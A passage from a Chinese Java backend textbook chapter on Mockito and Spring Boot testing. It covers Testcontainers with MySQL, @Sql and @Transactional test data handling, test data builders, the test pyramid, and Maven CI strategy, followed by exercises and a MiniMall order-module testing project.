这并不是说要放弃 H2。本章工程的全部测试也在真实的 MySQL 8.4 上运行过一遍：用环境变量把测试数据 源指向一个专门的练习库，48 个测试的结果与 H2 完全相同（ `mvn verify` 的汇总真实输出为 `Tests run:` `46` 与 `Tests run: 2, Skipped: 1` ，全部通过）：

**Shell**

```
export TEST_DB_URL='jdbc:mysql://localhost:3306/book_ch49?serverTimezone=UTC&characterEncoding=utf8'export TEST_DB_USERNAME=minimall
export TEST_DB_PASSWORD=minimall123mvn verify
```

结论是：日常的 Mapper 测试可以用 H2 快速运行；**涉及大小写、排序规则、时间精度、方言函数、锁与隔** **离级别的测试，必须在真实 MySQL 上运行**。最可靠、最省心的办法，是让测试自己启动一个真实的 MySQL。

**警告** **测试数据库必须是专用的** 种子脚本一开始就会 `DROP TABLE` （删除并重建 9 张表）， `spring.sql.init.mode: always` 会在每次启 动测试上下文时执行它。 `TEST_DB_URL` 只能指向专门的练习库或测试容器，绝对不能指向开发库、共享 的测试环境库，更不能指向任何保存真实数据的库。本章工程刻意使用 `TEST_DB_*` 这组独立的变量名， 避免与应用自己的 `DB_URL` 、 `DB_PASSWORD` 混用——开发者机器上很可能设置着后者。

### 49.13.2 Testcontainers 与 @ServiceConnection ADVANCED

**Testcontainers** 是一个 Java 测试库：测试开始时通过 Docker 启动一个真实的服务容器（MySQL、 Redis、RabbitMQ……），测试结束后自动销毁。每次运行都得到一个干净、版本确定、与生产一致的数据 库，不需要任何人手工准备环境。

**JUnit 扩展**

@Testcontainers 找到 @Container 字段

调用 Docker API

**Docker**

拉取 mysql:8.4 镜像（首次），启动容器，映射一个随机端口

等待“数据库已就绪”

**@ServiceConnection**

从容器取得 JDBC URL、用户名、密码，注册为连接信息

**Spring 测试上下文**

DataSource 连接容器，执行种子脚本

**测试方法**

在真实的 MySQL 8.4 上运行

测试类结束

**清理**

停止并删除容器；进程意外退出时由 Ryuk 容器兜底清理

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

### 在 Spring Boot 3.1 之前，测试要用 @DynamicPropertySource 把容器的地址、账号逐个搬进 spring.datasource.\* ；3.1 起， @ServiceConnection 自动完成这件事，Boot 识别容器类型（MySQL、 PostgreSQL、Redis、RabbitMQ 等），直接注册相应的连接信息。

**src/test/java/com/example/minimall/mapper/ProductSearchContainerIT.java** **Java**

@MybatisTest @AutoConfigureTestDatabase(replace = AutoConfigureTestDatabase.Replace.NONE)

@ActiveProfiles("test") _// 复用 test 配置中的种子脚本_ @Testcontainers(disabledWithoutDocker = true)

class ProductSearchContainerIT {

 @Container @ServiceConnection _// 用容器的地址、账号覆盖 spring.datasource.\*_ static MySQLContainer\<?\> mysql = new MySQLContainer\<\>("mysql:8.4");

 @Autowired ProductMapper productMapper;

 @Test void searchIsCaseInsensitiveOnMySql() {

 _// utf8mb4\_0900\_ai\_ci 排序规则不区分大小写：“java”能搜到“Java 编程入门”_ assertThat(productMapper.searchByName("java"))

 .extracting(Product::getName) .containsExactly("Java 编程入门");

 } }

### 逐个解释注解：

- **@Testcontainers** ：JUnit 5 扩展，负责启动和停止 @Container 字段。 disabledWithoutDocker = true 让没有 Docker 的机器自动跳过这个类，而不是报错（49.13.3 节）。
- **@Container static** ： static 字段在整个测试类中只启动一次；实例字段则每个测试方法都启动一个新容

### 器，慢得多。

- **@ServiceConnection** ：让 Spring Boot 用容器的连接信息创建数据源，它的优先级高于 application-

### test.yml 中的 H2 地址。种子脚本仍然由 test 配置中的 spring.sql.init 执行。

- **replace = Replace.NONE** ：Spring Boot 3.5 中 @AutoConfigureTestDatabase 默认会替换**任何**数据源， 必须显式关闭，否则容器启动了，测试却连到了嵌入式库上。

### 这个断言在 H2 上会失败（49.13.1 节的第一行），只有在真实 MySQL 上才成立——这正是为它启动一个容

### 器的理由。

### 多个测试类要共用同一个容器时，把容器声明成 Bean 更方便，Spring 测试框架的上下文缓存会让它们共享 同一个实例：

**src/test/java/com/example/minimall/support/MySqlContainerConfiguration.java** **Java**

@TestConfiguration(proxyBeanMethods = false) public class MySqlContainerConfiguration {

 @Bean @ServiceConnection

 MySQLContainer\<?\> mysqlContainer() { return new MySQLContainer\<\>("mysql:8.4");

 } }

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

测试类上 @Import(MySqlContainerConfiguration.class) 即可使用。同一个配置还能用于本地开发：配套工 程的 TestMiniMallApplication 用

SpringApplication.from(MiniMallApplication::main).with(MySqlContainerConfiguration.class).run(args ) 启动整个应用，数据库就是一个临时容器，开发者不用在本机安装 MySQL。Redis 和 RabbitMQ 的写法 类似： new RabbitMQContainer("rabbitmq:4.1-management") 加 @ServiceConnection ；Redis 通常用通用容 器类： new GenericContainer\<\>(DockerImageName.parse("redis:7.4")).withExposedPorts(6379) ，再用 @ServiceConnection(name = "redis") 告诉 Spring Boot 它是一个 Redis。这些写法笔者都编译验证过；本 机没有 Docker，无法运行。

**通俗理解** **每场考试临时搭建的考场** H2 像在教室里用课桌拼出来的“模拟考场”：随时能用，但桌椅尺寸、监考规则和正式考场并不完全一 样。Testcontainers 则是每场考试前按标准图纸**临时搭建一个和正式考场一模一样的考场**，考完立刻拆 除，下一场再搭一个新的。

技术上，“图纸”是 Docker 镜像（ mysql:8.4 ），“搭建”是启动容器，“一模一样”来自与生产相 同的镜像版本，“拆除”是测试结束时删除容器。代价是需要 Docker，并且每次启动容器要花几秒钟。

**版本说明** **Testcontainers 2.0** Spring Boot 3.5.16 管理的 Testcontainers 是 1.21.4，构件名为 org.testcontainers:mysql 、 junit- jupiter 。附录 D 实测，Spring Boot 4.x 管理的 Testcontainers 2.0.5 把构件改名为 testcontainers- mysql 、 testcontainers-junit-jupiter （旧名在 4.1.2 中报 version is missing ），并提供了新的非 泛型类 org.testcontainers.mysql.MySQLContainer ，旧的

org.testcontainers.containers.MySQLContainer 仍可使用但已弃用。 @ServiceConnection 的用法不 变。

### 49.13.3 没有 Docker 时怎么办

**调试训练** **Could not find a valid Docker environment** **现象（Symptom）**：把 ProductSearchContainerIT 的注解改成不带参数的 @Testcontainers ，在没有 安装 Docker 的机器上运行，测试类直接报错。

**错误信息（Error Message）**（真实输出，节选；省略了时间戳和包名，长行做了折行）：

INFO org.testcontainers.DockerClientFactory -- Testcontainers version: 1.21.4 INFO ...DockerMachineClientProviderStrategy -- docker-machine executable was not found on PATH ERROR ...DockerClientProviderStrategy -- Could not find a valid Docker environment. Please check configuration. Attempted configurations were:

As no valid configuration was found, execution cannot continue. See https://java.testcontainers.org/on\_failure.html for more details.

\[ERROR\] com.example.minimall.mapper.ProductSearchContainerIT -- Time elapsed: 0.894 s \<\<\< ERROR! org.testcontainers.containers.ContainerFetchException: Can't get Docker image:

RemoteDockerImage(imageName=mysql:8.4, imagePullPolicy=DefaultPullPolicy(), ...) Caused by: java.lang.IllegalStateException: Could not find a valid Docker environment. Please see logs and check configuration

**可能原因（Possible Causes）**：1. 本机没有安装 Docker；2. Docker Desktop 或 Docker Engine 没 有启动；3. 当前用户没有访问 Docker 守护进程的权限（Linux 上不在 docker 组中）；4. CI 运行环境

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

没有提供 Docker。 **排查过程（Investigation）**：1. 在同一个终端运行 `docker version` ，看客户端和服务端（Server）两 部分是否都有输出；2. 看 Testcontainers 的日志，“Attempted configurations were:”之后会列出尝 试过的连接方式（环境变量 `DOCKER_HOST` 、本地套接字或命名管道等）以及各自失败的原因；像上面这 样列表为空、只提示找不到 docker-machine，说明它在本机根本没有找到可以尝试的 Docker 端点， 通常就是 Docker 没有安装或没有启动；3. 确认是“启动容器失败”还是“拉取镜像失败”（后者通常 是网络或镜像仓库的问题）。

**根本原因（Root Cause）**：Testcontainers 通过 Docker API 启动容器，这台机器上没有可用的 Docker 环境。本书写作用的机器正是这种情况——测试代码完全正确，只是运行条件不满足。 **修复（Fix）**：安装并启动 Docker（第 51 章），或者让测试在没有 Docker 时跳过而不是失败：

**Java**

```
@Testcontainers(disabledWithoutDocker = true)
```

改回之后再运行，这个类被标记为跳过（真实输出）： `[WARNING] Tests run: 1, Failures: 0, Errors:` `0, Skipped: 1 ... in com.example.minimall.mapper.ProductSearchContainerIT` 。日志中仍会出现一条 “Could not find a valid Docker environment”的 ERROR，那是 Testcontainers 检测 Docker 时打 印的，属于预期行为。

**预防（Prevention）**：容器测试统一命名为 `*IT` ，由 `mvn verify` 运行（49.15 节）；在 CI 中保证有 Docker（GitHub Actions 的 Ubuntu 运行器自带 Docker，第 53 章）； `disabledWithoutDocker` 只用 于“本地没有 Docker 也能开发”，**CI 中被跳过的测试要视为失败**——可以在 CI 中检查测试报告的 Skipped 数量。

### 49.14 测试数据管理 SHOULD KNOW

测试之间互相干扰（第 48 章的调试训练）在数据库测试中最常见：上一个测试下的单、扣的库存，改变了下 一个测试的前提。本节介绍三种管理测试数据的方法。

### 49.14.1 @Sql：用脚本准备数据

`@Sql` 在测试方法执行之前（或之后）运行 SQL 脚本。端到端测试 `OrderFlowIT` 在类上声明它，每个测试方 法开始前都把种子数据恢复到初始状态：

`src/test/java/com/example/minimall/OrderFlowIT.java`**（节选）** **Java** `@SpringBootTest(webEnvironment = SpringBootTest.WebEnvironment.RANDOM_PORT)`

`@ActiveProfiles("test")` `@Sql("/db/minimall-seed.sql")` ` //  `_每个测试方法之前恢复种子数据：这里_`  @Transactional  `_回滚无效_ `class` `OrderFlowIT` {

```
    @LocalServerPort    int port;
    @Autowired
    JwtService jwtService;
    @Autowired
    JdbcTemplate jdbc;
```

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

 @MockitoBean NotificationSender notificationSender; _// 外部系统：不真的发短信_

 @Test void placeQueryAndCancelOrder() {

 RestClient client = RestClient.builder() .baseUrl("http://localhost:" + port)

 .defaultHeader("Authorization", "Bearer " + jwtService.createAccessToken(7L, "grace", List.of("USER"))) .build();

 _// 1. 下单：16 号无线鼠标 2 件 + 5 号折叠屏 1 件_ ResponseEntity\<OrderResponse\> created = client.post().uri("/api/orders")

 .contentType(MediaType.APPLICATION\_JSON) .body("""

 {"items":\[{"productId":16,"quantity":2},{"productId":5,"quantity":1}\]}""") .retrieve().toEntity(OrderResponse.class);

 assertThat(created.getStatusCode()).isEqualTo(HttpStatus.CREATED); OrderResponse order = created.getBody();

 assertThat(order.totalAmount()).isEqualByComparingTo("13257.00"); assertThat(stockOf(5)).isEqualTo(7);

 assertThat(stockOf(16)).isEqualTo(997); _// 事务提交后，监听器恰好通知了一次_

 then(notificationSender).should() .sendOrderCreated(argThat(e -\> e.orderNo().equals(order.orderNo())));

 _// 2. 查询、3. 取消：状态变为 CANCELLED，库存归还为 8 和 999（略）_ }

}

### @Sql 默认在测试方法之前执行，用 executionPhase = AFTER\_TEST\_METHOD 可以在之后执行清理脚本，用

### @SqlConfig 指定编码、语句分隔符和事务模式。脚本路径以 / 开头表示类路径根目录。这里直接复用了完 整的种子脚本：它先 DROP 再重建 9 张表，H2 上执行一次只要几十毫秒，换来的是“每个测试都从同一个 已知状态开始”。

这个测试是本章唯一真正监听端口的测试： RestClient （Spring 6.1 引入的同步 HTTP 客户端，新代码首 选，第 57 章详细介绍）发出真实的 HTTP 请求，经过 Tomcat、过滤器、Controller、Service、MyBatis 到 达 H2，并在事务提交后触发监听器。只有外部通知系统被 @MockitoBean 替换，并用 argThat 验证通知的订 单号与刚创建的订单一致。

## 49.14.2 @Transactional：测试结束自动回滚

### 在测试方法（或测试类）上加 @Transactional ，Spring 的 TransactionalTestExecutionListener 会在测试

### 方法开始前开启一个事务、结束后回滚它，测试中的所有写入都不会留下痕迹。 @MybatisTest 默认就是事务 性的，所以 ProductMapperTest 可以放心地把 18 号商品的库存扣到 0，下一个测试看到的仍是 12。确实想 保留数据时，用 @Commit 或 @Rollback(false) 。

### 但测试事务只在一个前提下有效：被测代码与测试运行在同一个线程、使用同一个事务。 RANDOM\_PORT 测试 正好打破了这个前提——请求由 Tomcat 的工作线程处理，在那个线程里开启、提交自己的事务，测试线程 上的事务根本管不到它。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

### 常见错误 在 RANDOM\_PORT 测试上加 @Transactional，以为数据会回滚

### 错误写法：一个 RANDOM\_PORT 测试类加上了 @Transactional ，两个测试方法各通过 HTTP 下一单“18

### 号人体工学键盘 7 件”（库存 12）。

### 后果：第一个测试通过，第二个测试失败（真实输出，节选）：

\>\>\> firstOrder 之后 18 号库存 = 5 \>\>\> secondOrder 开始时 18 号库存 = 5

\[ERROR\] TransactionalRandomPortTest.secondOrder -- \<\<\< FAILURE! expected: 201

 but was: 409

### 测试线程的事务确实回滚了，可是它里面什么也没有；真正的写入发生在服务器线程中，已经提交。第 二个测试面对的是只剩 5 件的库存，收到了 INSUFFICIENT\_STOCK 。

### 正确写法： RANDOM\_PORT 测试用 @Sql 在每个测试前恢复数据（如 OrderFlowIT ），或者每个测试使用

### 互不重叠的数据。同理，被测代码中用 REQUIRES\_NEW 开启的事务、 @Async 线程中的写入，也都不受测 试事务控制。

### 第 39 章还指出了测试事务的另一个副作用：被测方法不再是事务的发起者， AFTER\_COMMIT 监听器永远不会 执行，提交时才暴露的约束错误也看不到。所以“验证事务行为本身”的测试不要加 @Transactional ；只验 证查询和 SQL 映射的测试，用它最方便。

## 49.14.3 测试数据构建器

### 单元测试中到处都要创建 Product 。如果每次都写七八行 setter，测试会被准备代码淹没，读者看不出哪个 字段才是这个用例的关键。测试数据构建器（Test Data Builder）为每个字段提供合理的默认值，测试只写 与本用例有关的字段：

**src/test/java/com/example/minimall/support/TestData.java（节选，部分方法压缩为一行）** **Java**

public static final Clock FIXED\_CLOCK = Clock.fixed(Instant.parse("2026-03-15T08:30:00.700Z"), ZoneOffset.UTC);

public static ProductBuilder aProduct() { return new ProductBuilder();

}

public static final class ProductBuilder { private Long id = 5L; _// 默认值取自种子数据：折叠屏 Fold 2_

 private String name = "折叠屏 Fold 2"; private BigDecimal price = new BigDecimal("12999.00");

 private int stock = 8; private ProductStatus status = ProductStatus.ON\_SALE;

 public ProductBuilder id(long id) { this.id = id; return this; } public ProductBuilder price(String price) { this.price = new BigDecimal(price); return this; } public ProductBuilder offSale() { this.status = ProductStatus.OFF\_SALE; return this; } _// name(...)、stock(...) 与 build() 略_

}

### 于是 aProduct().id(18).name("人体工学键盘").price("699.00").stock(12).build() 一眼就能看出：这个用

### 例关心的是“库存 12 件的人体工学键盘”； aProduct().id(4).offSale().build() 关心的只是“已下架”。 将来 Product 增加一个必填字段，只需要修改构建器的默认值，几十个测试不用动。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

### 最佳实践 让测试数据有据可查

1. 构建器的默认值取自共享种子数据（第 20 章），单元测试与集成测试说的是同一批“商品”，期望

### 值可以互相印证；

2. 需要固定的“现在”、订单号时，用 `FIXED_CLOCK` 、 `ORDER_NO` 这类命名常量，不要在各个测试里散

### 落魔法值；

3. 集成测试依赖种子数据中的某个事实（“19 号订单属于 bob 且待支付”）时，在测试中用注释写 明，种子数据变化时能快速找到受影响的测试；
4. 一个测试只修改它自己创建的数据，或者在测试前用 `@Sql` 恢复，绝不依赖其他测试留下的数据。

### 49.15 测试金字塔在 Spring Boot 项目中的落地 MUST KNOW

### 第 48 章介绍了测试金字塔：底层是大量快速的单元测试，中间是适量的集成测试，顶端是少量端到端测试。 本章的各种工具正好填满了这座金字塔在 Spring Boot 项目中的每一层。

### 49.15.1 每一层写什么测试

| **被测代码** | **测试方式** | **主要工具** | **回答的问题** |
| --- | --- | --- | --- |
| 纯逻辑：金额计算、状态转换、订单号格式 | 纯 JUnit | 真实对象、 `Clock.fixed` 、参数化测试 | 计算对不对 |
| Service 的业务规则 | 单元测试 | `@Mock` 、BDDMockito、ArgumentCaptor | 规则与分支对不对、保存了什么 |
| Controller 与 Web 层 | 切片测试 | `@WebMvcTest` 、MockMvc、 `@MockitoBean` | 路由、校验、JSON、状态码、错误码 |
| 安全规则 | 切片 +集成 | 导入的 `SecurityConfig` 、`@WithMiniMallUser` 、真实 JWT | 谁能访问、令牌是否被正确处理 |
| Mapper 与 SQL | 切片测试 | `@MybatisTest` 、H2 或真实 MySQL | SQL、映射、条件更新对不对 |
| 方言相关的 SQL | 容器测试 | Testcontainers、 `@ServiceConnection` | 在真正的 MySQL 上对不对 |
| 关键业务流程 | 端到端 | `@SpringBootTest(RANDOM_PORT)` 、`RestClient` 、 `@Sql` | 装配在一起之后对不对 |

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

### 49.15.2 本章工程的测试分布

端到端与容器测试 2 个 OrderFlowIT、

ProductSearchContainerIT mvn verify 运行，约 10 秒

完整上下文集成测试 12 个 真实 JWT、权限矩阵

共用一个上下文

切片测试 16 个 Controller 10 个、Mapper 6 

个 每种切片一个上下文

单元测试 18 个 Service、监听器、订单号、

Mockito 演示 不启动 Spring，毫秒级

在笔者机器上， `mvn test` 运行底下三层共 46 个测试，总耗时约 19 秒（其中大部分是 Maven 自身的启动和 3 个上下文的创建）； `mvn verify` 再运行 2 个 `*IT` ，含打包在内约 50 秒。这个比例不是要你照抄的数字， 它体现的是一个原则：**越往上，测试越慢、越贵、失败时越难定位，所以只放少量最关键的流程**；绝大多数规 则在底层用毫秒级的测试覆盖。

与之相反的形态被称为“冰淇淋筒”：几乎没有单元测试，大量依赖手工点击和端到端测试。它的典型症状是 “改一行代码要等半小时才知道对不对”“测试经常莫名其妙失败，大家习惯性地重跑”。

### 49.15.3 CI 中的运行策略

Maven 天然支持把测试分成两组：**surefire** 插件在 `test` 阶段运行 `*Test` 类，**failsafe** 插件在 `integration-test` 阶段运行 `*IT` 类，并在 `verify` 阶段汇报结果（这样即使集成测试失败， `post-` `integration-test` 阶段的清理步骤也能执行）。Spring Boot 的父 POM 已经为 failsafe 配置好了执行目 标，只需要声明插件：

`pom.xml`**（节选）** **XML** `<!-- mvn verify`_：再运行端到端与容器测试（_`*IT`_），见_`  49.15  `_节_`  --> `

```
<plugin>
```

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试 \<groupId\>org.apache.maven.plugins\</groupId\>

 \<artifactId\>maven-failsafe-plugin\</artifactId\> \<configuration\>

 \<argLine\>@{argLine} -javaagent:${org.mockito:mockito-core:jar}\</argLine\> \</configuration\>

\</plugin\>

mvn verify 的真实输出（节选）清楚地显示了两个阶段：

\[INFO\] --- surefire:3.5.6:test (default-test) @ ch49-mockito-spring-test --- \[INFO\] Tests run: 46, Failures: 0, Errors: 0, Skipped: 0

\[INFO\] --- failsafe:3.5.6:integration-test (default) @ ch49-mockito-spring-test --- \[WARNING\] Tests run: 1, Failures: 0, Errors: 0, Skipped: 1, ... -- in ...ProductSearchContainerIT \[INFO\] Tests run: 1, Failures: 0, Errors: 0, Skipped: 0, ... -- in com.example.minimall.OrderFlowIT \[INFO\] Tests run: 2, Failures: 0, Errors: 0, Skipped: 1

\[INFO\] --- failsafe:3.5.6:verify (default) @ ch49-mockito-spring-test --- \[INFO\] BUILD SUCCESS

在团队中，一种常见的分层运行策略是：

1. **每次推送**：运行 mvn test ，几十秒内给出反馈，失败就阻止合并；
2. **每个合并请求**：在有 Docker 的 CI 运行器上运行 mvn verify ，包括 Testcontainers 测试，并把 Skipped 数量不为零视为失败；
3. **每晚或发布前**：运行全部测试并生成覆盖率报告（第 48 章的 JaCoCo），关注“关键模块的覆盖率是否 下降”，而不是追求一个全局数字。

第 53 章会把这种分层思路写成 GitHub Actions 工作流（那里用 JUnit 5 标签和 Maven profile 区分集成测 试，而不是本章的 \*IT 命名；两种做法选一种并保持一致即可）。无论哪一层，**不稳定的测试都要立刻修复** **或隔离**：一个“偶尔失败、重跑就好”的测试，会让团队学会无视红色，那比没有测试更危险。

**开发者思维** **一个功能到底该写几层测试？** 以“下单”为例，它值得每一层都有：规则多而重要，Service 单元测试逐条覆盖；接口是前端的契约， Controller 切片锁定状态码和错误码；SQL 有条件更新，Mapper 测试验证；涉及钱和库存，再加一个 端到端测试走一遍真实链路。

而“查询分类列表”这种简单接口，一个 Controller 切片测试加一个 Mapper 测试就够了，为它写 Service 单元测试往往只是把“调用 Mapper、转换 DTO”复述一遍。判断标准是：**这一层有没有可能** **独立出错？出错的代价有多大？** 测试的目的是用最低的成本获得足够的信心，而不是让每个类都有一个 对应的测试类。

### 49.16 本章练习

### 一、概念题

**练习 49-1**　下面六种用法中的替身，分别属于 Dummy、Stub、Fake、Mock、Spy 中的哪一种？（1）测 试 getOrder 时传给 OrderService 构造器、从未被调用的 ApplicationEventPublisher 替身；（2） given(productMapper.findById(5L)).willReturn(Optional.of(fold)) ；（3） Clock.fixed(...) ；（4）

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

### then(notificationSender).should().sendOrderCreated(event) 中的 notificationSender ；（5） spy(new ArrayList\<\>()) 后只替换了 size() ；（6）集成测试使用的 H2 内存库。

### 练习 49-2　为什么本章不 mock Clock ，却在 OrderServiceTest 中 mock 了 OrderNoGenerator ？为什么 在 OrderNoGeneratorTest 中又不需要任何 mock？

### 练习 49-3　比较 @Mock 、 @Spy 、 @MockitoBean 、 @MockitoSpyBean ：它们由谁处理、替身在不在 Spring 容器中、各自适合什么场景？

### 练习 49-4　为下面每一项选择最合适的测试方式，并说明理由：（1）总金额按“单价 × 数量”求和；

### （2） decreaseStock 在库存不足时影响 0 行；（3） OrderResponse 序列化后的字段名与时间格式；（4） 只有 MERCHANT 角色的用户访问订单接口得到 403；（5）商品搜索不区分大小写；（6）下单回滚时不发 送通知。

## 二、代码阅读题

### 练习 49-5　写出下面代码的打印结果，并判断两个 verify 是否通过。

**Java**

ProductMapper m = mock(ProductMapper.class); when(m.decreaseStock(5L, 1)).thenReturn(1, 0);

System.out.println(m.decreaseStock(5L, 1)); System.out.println(m.decreaseStock(5L, 1));

System.out.println(m.decreaseStock(5L, 1)); System.out.println(m.decreaseStock(5L, 2));

System.out.println(m.findById(5L).isPresent());

verify(m, times(3)).decreaseStock(5L, 1); verify(m).decreaseStock(anyLong(), anyInt());

### 练习 49-6　某同学复制 OrderControllerTest 时漏掉了 @MockitoBean JwtService jwtService; ，其余不

### 变（仍然 @Import 了 SecurityConfig 和三个安全组件）。测试会怎样失败？报错信息中的“Parameter 1 of method securityFilterChain”指的是什么？

### 练习 49-7　下面的测试有四处问题（有的会导致误报，有的会导致不稳定，有的只是浪费时间），请逐一

### 指出并改正。

**Java**

@SpringBootTest _// 只为测试一条金额规则_ class OrderRuleTest {

 @Autowired OrderService orderService; @MockitoBean ProductMapper productMapper;

 @MockitoBean ApplicationEventPublisher eventPublisher;

 @Test void totalAmount() {

 _// ……打桩略……_ OrderResponse r = orderService.createOrder(7L, orderOf(5, 1));

 assertThat(r.totalAmount()).isEqualTo(new BigDecimal("12999.0")); verify(eventPublisher, never()).publishEvent(any());

 } }

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

另外，它的 Controller 版本中有一行 .andExpect(jsonPath("$.errors\[0\].field").value("items\[0\].productId")) ，这一行有什么隐患？ **练习 49-8**　下面五个测试类在同一次 mvn test 中运行，Spring 测试框架一共会创建几个上下文？（A） @WebMvcTest(OrderController.class) ， @Import 安全配置， @MockitoBean 了 OrderService 、 JwtService ， @ActiveProfiles("test") ；（B）与 A 相同，但多了一个 @MockitoBean NotificationSender ；（C） @SpringBootTest + @AutoConfigureMockMvc + @ActiveProfiles("test") ； （D）与 C 相同，另外在类上加了 @Transactional ；（E）与 C 相同，另外有 @MockitoBean NotificationSender 。

## 三、编程练习

### 练习 49-9　为 OrderService.getOrder 的成功路径编写单元测试：订单属于当前用户时，返回的响应包含

### 两条明细，小计正确， remark 为 null ，并且没有访问 ProductMapper 。

### 练习 49-10　为 GET /api/orders/abc （路径参数不是数字）编写切片测试，期望 400 与错误码

### MALFORMED\_REQUEST 。先观察在原始的 GlobalExceptionHandler 下测试的实际结果，再修复处理器。（配套 源码已经包含答案；想自己复现，先注释掉 handleTypeMismatch 方法。）

### 练习 49-11　用 @ParameterizedTest + @CsvSource 为订单接口编写“身份 × 接口 → 期望状态码”的权限

### 矩阵测试，令牌用 JwtService 真实签发，至少覆盖匿名、本人、他人、只有 MERCHANT 角色、取消已支 付订单五种情况。

### 练习 49-12　把 49.7.4 节的 OverMockedOrderServiceTest 改写成一个合格的测试，并说明每一处改动的理

### 由。改写后，重新做 49.7.4 节的两个实验，结果应该怎样变化？

## 四、调试练习

### 练习 49-13　下面的切片测试在启动阶段就失败了。

**Java**

@WebMvcTest(OrderController.class) @Import({SecurityConfig.class, RestAuthenticationEntryPoint.class,

 RestAccessDeniedHandler.class, ErrorResponseWriter.class}) @ActiveProfiles("test")

class MockInsteadOfMockitoBeanTest { @Autowired MockMvc mockMvc;

 @Mock OrderService orderService; _// 写成了 @Mock_ @MockitoBean JwtService jwtService;

 _// ..._ }

Parameter 0 of constructor in com.example.minimall.controller.OrderController required a bean of type 'com.example.minimall.service.OrderService' that could not be found.

### 练习 49-14　一个 Mapper 测试只写了 @MybatisTest 和 @ActiveProfiles("test") ，没有写

### @AutoConfigureTestDatabase 。测试配置中的 H2 地址明明带着 MODE=MySQL ，上下文却在执行种子脚本时失 败：

Caused by: org.springframework.jdbc.datasource.init.ScriptStatementFailedException: Failed to execute SQL script statement #1 of class path resource \[db/minimall-seed.sql\]: SET NAMES utf8mb4

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

Caused by: org.h2.jdbc.JdbcSQLSyntaxErrorException: Syntax error in SQL statement "SET \[\*\]NAMES utf8mb4"; expected "@, AUTOCOMMIT, EXCLUSIVE, IGNORECASE, PASSWORD, ..."

### 练习 49-15　为了“少写几个类”，某同学的切片测试只写了 @Import(SecurityConfig.class) ，并且 @MockitoBean 了 OrderService 和 JwtService 。报错如下，请修复，并说明怎样从这类报错快速判断该用 @Import 还是 @MockitoBean 。

Parameter 2 of method securityFilterChain in com.example.minimall.config.SecurityConfig required a bean of type 'com.example.minimall.security.RestAuthenticationEntryPoint'

that could not be found.

### 练习 49-16　下面的集成测试想验证“下单成功后会发送通知”，接口返回了 201，验证却失败了。

**Java**

@SpringBootTest @AutoConfigureMockMvc

@ActiveProfiles("test") @Transactional _// 想让测试数据自动回滚_

class TransactionalNotificationTest { @MockitoBean NotificationSender notificationSender;

 _// ……用真实 JWT 调用 POST /api/orders，断言 201 之后：_ _// then(notificationSender).should().sendOrderCreated(any());_

}

Wanted but not invoked: notificationSender.sendOrderCreated(\<any\>);

-\> at com.example.minimall.event.NotificationSender.sendOrderCreated(NotificationSender.java:13) Actually, there were zero interactions with this mock.

## 五、实践任务

### 练习 49-17　按 49.13.1 节的方法，用 TEST\_DB\_URL 把配套工程的全部测试在你自己的 MySQL 练习库上运 行一遍。然后写一个“在 H2 上失败、在 MySQL 上通过”的 Mapper 测试，思考它应该放在哪一类测试 中、在 CI 中怎样保证它一定被执行。

### 练习 49-18　打开测试上下文缓存的 DEBUG 日志，统计你的项目（或配套工程）运行 mvn test 时创建了 几个上下文。设计一个团队统一使用的组合注解 @MiniMallWebMvcTest ，把 @WebMvcTest 、安全配置的 @Import 和 @ActiveProfiles("test") 合在一起，并说明它对上下文缓存和可维护性的好处。

### 49.17 迷你项目：MiniMall 订单模块完整测试

## 项目需求

### 为 MiniMall 订单模块的三个接口编写一套完整的自动化测试，让任何人修改订单相关代码之后，几十秒内就 能知道有没有破坏已有功能：

- POST /api/orders 下单：201 + Location ；校验失败 400；商品不存在 404；已下架、库存不足 409；
- GET /api/orders/{id} 查询：本人 200；他人或不存在 404（不暴露订单是否存在）；
- POST /api/orders/{id}/cancel 取消：待支付订单取消成功并归还库存；已取消的订单幂等返回 200；其 他状态 409 ORDER\_CANNOT\_CANCEL ；

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

- 三个接口都要求 `USER` 角色：匿名 401，只有 `MERCHANT` 角色 403。

### 功能清单（要编写的测试）

| **层次** | **测试类** | **至少覆盖** |
| --- | --- | --- |
| Service 单元测试 | `OrderServiceTest` | 下单成功（金额、快照、事件）、三种扣减失败、合并与加锁顺序；查询本人与他人；取消成功、幂等、状态不允许 |
| 监听器单元测试 | `OrderEventListenerTest` | 转发通知；通知失败只记录日志、不抛异常 |
| Controller 切片 | `OrderControllerTest` | 201 与 JSON；400 字段错误与格式错误；404、409 错误体；401、403；Bearer 令牌经过真实过滤器 |
| Mapper 切片 | `ProductMapperTest` 、`OrderMapperTest` | 列映射；条件扣减的四种情况；插入回填主键；归属查询；状态机条件更新 |
| 安全集成测试 | `JwtSecurityIntegrationTest` | 真实令牌：本人 200、他人 404、过期 401、伪造 401、角色不足 403 |
| 端到端测试 | `OrderFlowIT` | 下单 → 查询 → 取消，检查库存变化与通知 |

### 技术要求

1. Spring Boot 3.5.x，JUnit 5 + Mockito + AssertJ；切片中替换 Bean 一律用 `@MockitoBean` 。
2. Service 测试不启动 Spring，时钟用 `Clock.fixed` ，商品与订单用测试数据构建器创建。
3. Controller 测试必须 `@Import` 自己的安全配置；断言错误体的 `code` ，字段错误用 JsonPath 过滤表达

式。

4. Mapper 与集成测试默认使用 H2（MySQL 模式）与共享种子数据；至少一次在真实 MySQL 上运行全部 测试。
5. 端到端测试命名为 `*IT` ，由 `mvn verify` 运行；测试之间不共享可变数据。

### 实现步骤提示

1. 先为三个接口写出“规则表”（参考 49.8.1 节），每条规则标注由哪一层测试负责；
2. 从最底层开始： `TestData` 构建器 → `OrderServiceTest` → `OrderEventListenerTest` ；
